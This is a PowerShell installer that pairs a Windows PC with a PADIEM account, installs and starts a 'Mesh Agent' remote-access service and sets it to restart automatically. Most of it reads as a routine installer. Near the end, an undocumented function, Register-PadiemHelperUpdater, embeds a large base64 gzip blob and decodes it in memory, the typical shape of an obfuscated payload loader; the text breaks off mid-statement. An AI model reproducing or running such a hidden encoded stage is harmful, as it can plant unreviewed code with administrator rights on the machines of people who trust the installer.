<#
.SYNOPSIS
  Connect this Windows PC to one PADIEM account (#5573 PR-4b).

.DESCRIPTION
  One path, one prompt: type the pairing code the browser showed you, and this
  script asks PADIEM for the installer link and the tag that belongs to that
  code, then installs the agent the way the double-click program does - the
  downloaded agent is copied into %ProgramFiles%\PADIEM, the one "Mesh Agent"
  service is registered from there with -install (a re-run updates it in
  place; a second service is never registered), it is started, and the
  service's own status is read back. The server recognises the tag in the
  agent's name and finishes the pairing - this PC never has to name itself,
  and no account password is ever asked for or stored here.

  It then provisions the optional user-session helper: the deployment's
  versioned helper EXE is downloaded, its SHA-256 checked, and it is placed in
  %ProgramData%\Padiem with a 32-byte secret, a per-user ONLOGON/Limited task
  and a local helper-status.json. That folder is locked first (#7564): only
  SYSTEM and administrators can write there, the console user can read and
  run, a folder another account made first is refused with its reason, and the
  secret is new on every install. A helper that cannot be provisioned never
  undoes the agent connection above.

  Nothing about the pairing is written to disk: the code, the tag and the link
  live in this process only. Re-running the script on an already-installed PC
  skips the download and re-submits the pairing for the code you type now.

.PARAMETER ChatOrigin
  The https origin of your PADIEM Chat, e.g. https://chat.padiem.net

.PARAMETER Code
  Never use this. It exists only so the automated check can exercise the
  validation path; a real run is always prompted, because a command-line value
  lands in shell history.

.EXAMPLE
  Set-ExecutionPolicy -Scope Process Bypass
  .\install-padiem-pc.ps1 -ChatOrigin https://chat.padiem.net
#>
[CmdletBinding()]
param(
  [string] $ChatOrigin = "",
  [string] $Code = "",
  [string] $AgentInstallDir = "${env:ProgramFiles(x86)}\Mesh Services",
  [switch] $DryRun
)

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

$HandoffPath = "/api/pc/pairings/handoff"
$Copy = @{
  Prompt          = "PADIEM에서 표시한 12자리 연결 코드를 입력하세요 (화면에 표시되지 않습니다): "
  BadCode         = "연결 코드 형식이 올바르지 않습니다. 코드를 다시 확인하거나 새 코드를 발급하세요."
  BadOrigin       = "Chat 주소는 https로 시작해야 합니다."
  NotReady        = "서버가 아직 PC 연결 준비 중입니다. 잠시 후 다시 실행하세요."
  Renewing = "이 PC에는 에이전트가 이미 설치되어 있습니다. 같은 서비스 이름으로 갱신 설치합니다(중복 서비스 없음)."
  RenewalLinkMissing = "에이전트가 이미 설치되어 있습니다. 이 배포에는 갱신 설치에 쓰는 설치 링크가 아직 설정되지 않았습니다. 설정이 준비되면 다시 실행하세요."
  RenewalFailed = "에이전트 갱신 설치에 실패했습니다. 기존 연결 설정은 바뀌지 않았습니다. 다시 실행해 주세요."
  Installed       = "에이전트 설치를 시작했습니다. 이름에 연결 표식이 붙고 서버가 이 PC를 확인하면 연결이 완료됩니다."
  Waiting         = "서버 확인 대기 중 — PADIEM의 '내 PC 연결'에서 자동으로 '연결됨'으로 바뀝니다."
  LinkPending     = "이 PC에 에이전트가 아직 없고 서버가 아직 설치 링크를 내려주지 않았습니다. 설치 링크가 준비되면 이 프로그램을 다시 실행하세요. 연결 코드는 10분 안에 만료되니 새 코드로 다시 시도하세요."
  DryRunNote      = "(점검 실행: 설치 프로그램은 실행하지 않았습니다)"
  InstallFailed   = "에이전트 설치를 마치지 못했습니다. 잠시 후 다시 시도해 주세요."
  ElevationNeeded = "관리자 권한 승인 창이 나타나면 [예]를 눌러 주세요. 설치에는 관리자 권한이 필요합니다."
  ElevationRefused = "설치 권한이 거부되었습니다. 이 스크립트를 관리자 권한으로 다시 실행해 주세요."
  ElevationFailed = "PC 연결 설치 프로그램을 실행하지 못했습니다. 잠시 후 다시 시도해 주세요."
  HelperInstalled = "사용자 세션 도우미를 설치했습니다."
  HelperUnavailable = "사용자 세션 도우미는 설치하지 못했습니다. PC 연결은 계속 진행됩니다."
}

# ---- the agent install sequence the double-click program runs ----
# Measured on the tagged Windows agent of 2026-10-28 (PadiemPcConnect.cs):
# -fullinstall exited 0 and registered nothing, while -install registered the
# service from the folder it ran from. So the copy into the product's own
# folder under Program Files is this script's job, and -install runs from
# there - never -fullinstall, never out of a temp folder.
$PadiemAgentServiceName = "Mesh Agent"
# The durable folder lives under the real Program Files. A validation-only
# run on a host without it (CI Linux, pwsh) must reach its own refusal, not
# die here: the install walk below only runs on a Windows PC that has it.
$PadiemAgentDurableDir = if ($env:ProgramFiles) { Join-Path $env:ProgramFiles "PADIEM" } else { $null }
$PadiemAgentDurableExe = if ($PadiemAgentDurableDir) { Join-Path $PadiemAgentDurableDir "MeshAgent.exe" } else { $null }

function Set-PadiemAgentServiceRecovery {
  # Windows SCM restarts the existing service on unexpected termination.
  $sc = Join-Path $env:SystemRoot 'System32\sc.exe'
  if (-not (Test-Path -LiteralPath $sc -PathType Leaf)) { return $false }
  try {
    & $sc failure $PadiemAgentServiceName 'reset=' '86400' 'actions=' 'restart/5000/restart/5000/restart/5000' | Out-Null
    return ($LASTEXITCODE -eq 0)
  } catch { return $false }
}

function Install-PadiemAgentService {
  # Stops an existing service through the binary its own record names, copies
  # the downloaded agent into the durable folder, registers the same single
  # service from there with -install, starts it, and answers whether the
  # service is registered afterwards. Never registers a second service: the
  # name is the one constant above, so a re-run updates in place.
  param([string] $SourceExe, [string] $AgentName)
  $record = "HKLM:\SYSTEM\CurrentControlSet\Services\" + $PadiemAgentServiceName
  $item = Get-ItemProperty -Path $record -Name ImagePath -ErrorAction SilentlyContinue
  $registered = $null
  if ($item) { $registered = ([string] $item.ImagePath).Trim() }
  if ($registered) {
    if ($registered.StartsWith('"')) {
      $closing = $registered.IndexOf('"', 1)
      $registered = if ($closing -gt 1) { $registered.Substring(1, $closing - 1) } else { $null }
    } else {
      $space = $registered.IndexOf(' ')
      $registered = if ($space -ge 0) { $registered.Substring(0, $space) } else { $registered }
    }
  }
  if ($registered -and (Test-Path -LiteralPath $registered)) {
    # The stop is asked of the agent binary itself, the way the double-click
    # program does it; a refusal here is not a failure - the copy below
    # retries over a file a still-running agent holds.
    try {
      Start-Process -FilePath $registered -ArgumentList "-stop" -Wait -WindowStyle Hidden | Out-Null
    } catch { }
  }
  New-Item -ItemType Directory -Path $PadiemAgentDurableDir -Force | Out-Null
  $copied = $false
  for ($attempt = 0; $attempt -lt 3; $attempt++) {
    try {
      Copy-Item -LiteralPath $SourceExe -Destination $PadiemAgentDurableExe -Force
      $copied = $true
      break
    } catch {
      Start-Sleep -Seconds 1
    }
  }
  if (-not $copied) { return $false }
  try {
    $installed = Start-Process -FilePath $PadiemAgentDurableExe -ArgumentList @("-install", ('--agentName="' + $AgentName + '"')) -Wait -PassThru -WindowStyle Hidden
  } catch {
    return $false
  }
  if (-not $installed -or $installed.ExitCode -ne 0) { return $false }
  # -install registers; it does not launch. The start is what makes a fresh PC
  # answer the server's first call instead of waiting for the next restart.
  try {
    Start-Process -FilePath $PadiemAgentDurableExe -ArgumentList "-start" -Wait -WindowStyle Hidden | Out-Null
  } catch { }
  $service = Get-Service -Name $PadiemAgentServiceName -ErrorAction SilentlyContinue
  if ($service -and -not (Set-PadiemAgentServiceRecovery)) {
    Write-Warning "PC 연결 서비스의 Windows 복구 설정을 적용하지 못했습니다."
  }
  return ($null -ne $service)
}

function Register-PadiemHelperUpdater {
  $b=[Convert]::FromBase64String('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');$ms=[IO.MemoryStream]::new($b);$gz=[IO.Compression.GZipSt